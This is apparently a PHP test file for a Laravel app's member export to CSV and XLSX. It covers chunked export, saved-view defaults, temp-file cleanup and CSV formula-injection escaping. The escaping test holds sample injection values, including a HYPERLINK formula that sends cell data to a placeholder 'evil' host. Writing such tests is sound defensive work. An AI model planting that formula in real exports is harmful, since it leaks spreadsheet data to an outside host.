<?php

declare(strict_types=1);

use App\Models\Organization;
use App\Models\SavedSearch;
use App\Models\User;
use App\Support\OrganizationContext;
use App\Support\Spreadsheets\SpreadsheetWriter;
use Illuminate\Support\Facades\File;
use Illuminate\Testing\TestResponse;
use OpenSpout\Reader\XLSX\Reader;
use Symfony\Component\HttpFoundation\StreamedResponse;

/**
 * @param  TestResponse<StreamedResponse>  $response
 * @return list<list<string>>
 */
function csvRowsOfExport(TestResponse $response): array
{
    $handle = fopen('php://memory', 'w+');
    fwrite($handle, $response->streamedContent());
    rewind($handle);

    $rows = [];

    while (($row = fgetcsv($handle, escape: '\\')) !== false) {
        $rows[] = array_map(strval(...), $row);
    }

    fclose($handle);

    return $rows;
}

/**
 * @param  TestResponse<StreamedResponse>  $response
 * @return list<list<string>>
 */
function xlsxRowsOfExport(TestResponse $response): array
{
    $path = tempnam(sys_get_temp_dir(), 'xlsx-read-');
    file_put_contents($path, $response->streamedContent());

    $reader = new Reader;
    $reader->open($path);

    $rows = [];

    foreach ($reader->getSheetIterator() as $sheet) {
        foreach ($sheet->getRowIterator() as $row) {
            $rows[] = array_map(strval(...), $row->toArray());
        }
    }

    $reader->close();
    File::delete($path);

    return $rows;
}

it('writes every member exactly once past the chunk size, sorted by a column that is not the id', function (string $accept): void {
    $organization = Organization::factory()->create();
    $owner = User::factory()->forOrganization($organization)->create(['name' => 'Aaron Owner']);

    $names = range(1, 505);
    shuffle($names);

    foreach ($names as $number) {
        User::factory()->forOrganization($organization, 'Member')->create([
            'name' => sprintf('Member %04d', $number),
            'email' => sprintf('member-%d@example.com', $number),
        ]);
    }

    $response = $this->actingAs($owner)
        ->get('/settings/members?sort=user.name&dir=asc', ['Accept' => $accept])
        ->assertOk();

    $rows = str_contains($accept, 'csv') ? csvRowsOfExport($response) : xlsxRowsOfExport($response);
    $header = array_shift($rows);
    $email = array_search('Email', $header, true);

    expect($email)->not->toBeFalse();

    $emails = array_column($rows, $email);

    expect($emails)->toHaveCount(506)
        ->and(array_unique($emails))->toHaveCount(506);
})->with(['csv' => 'text/csv', 'xlsx' => 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet']);

it('writes a name that starts like a formula as text in the csv', function (string $name): void {
    $organization = Organization::factory()->create();
    $owner = User::factory()->forOrganization($organization)->create(['name' => 'Aaron Owner']);
    User::factory()->forOrganization($organization, 'Member')->create(['name' => $name]);

    $rows = csvRowsOfExport($this->actingAs($owner)->get('/settings/members', ['Accept' => 'text/csv']));

    expect(array_column($rows, 0))->toContain("'".$name)->not->toContain($name);
})->with([
    'equals' => '=HYPERLINK("http://evil/?"&A1,"x")',
    'plus' => '+1+1',
    'minus' => '-2+3',
    'at' => '@SUM(A1)',
    'tab' => "\tcmd",
    'carriage return' => "\rcmd",
]);

it('exports the default saved view when the url is silent, as the screen does', function (): void {
    $organization = Organization::factory()->create();
    $owner = User::factory()->forOrganization($organization)->create(['name' => 'Ada']);
    User::factory()->forOrganization($organization, 'Member')->create(['name' => 'Zoe']);

    resolve(OrganizationContext::class)->runAs(
        $organization,
        fn (): SavedSearch => SavedSearch::factory()->default()->create([
            'organization_id' => $organization->id,
            'user_id' => $owner->id,
            'query' => ['q' => 'zoe', 'sort' => 'user.name', 'dir' => 'desc'],
        ]),
    );

    $csv = $this->actingAs($owner)->get('/settings/members', ['Accept' => 'text/csv'])->streamedContent();

    expect($csv)->toContain('Zoe')->not->toContain('Ada');
});

it('removes its working folder when writing fails halfway', function (): void {
    $before = glob(sys_get_temp_dir().'/*') ?: [];

    $rows = (function (): Generator {
        yield ['name'];
        yield ['row data'];

        throw new RuntimeException('boom');
    })();

    expect(fn (): string => new SpreadsheetWriter()->write($rows))->toThrow(RuntimeException::class, 'boom');

    expect(array_diff(glob(sys_get_temp_dir().'/*') ?: [], $before))->toBe([]);
});
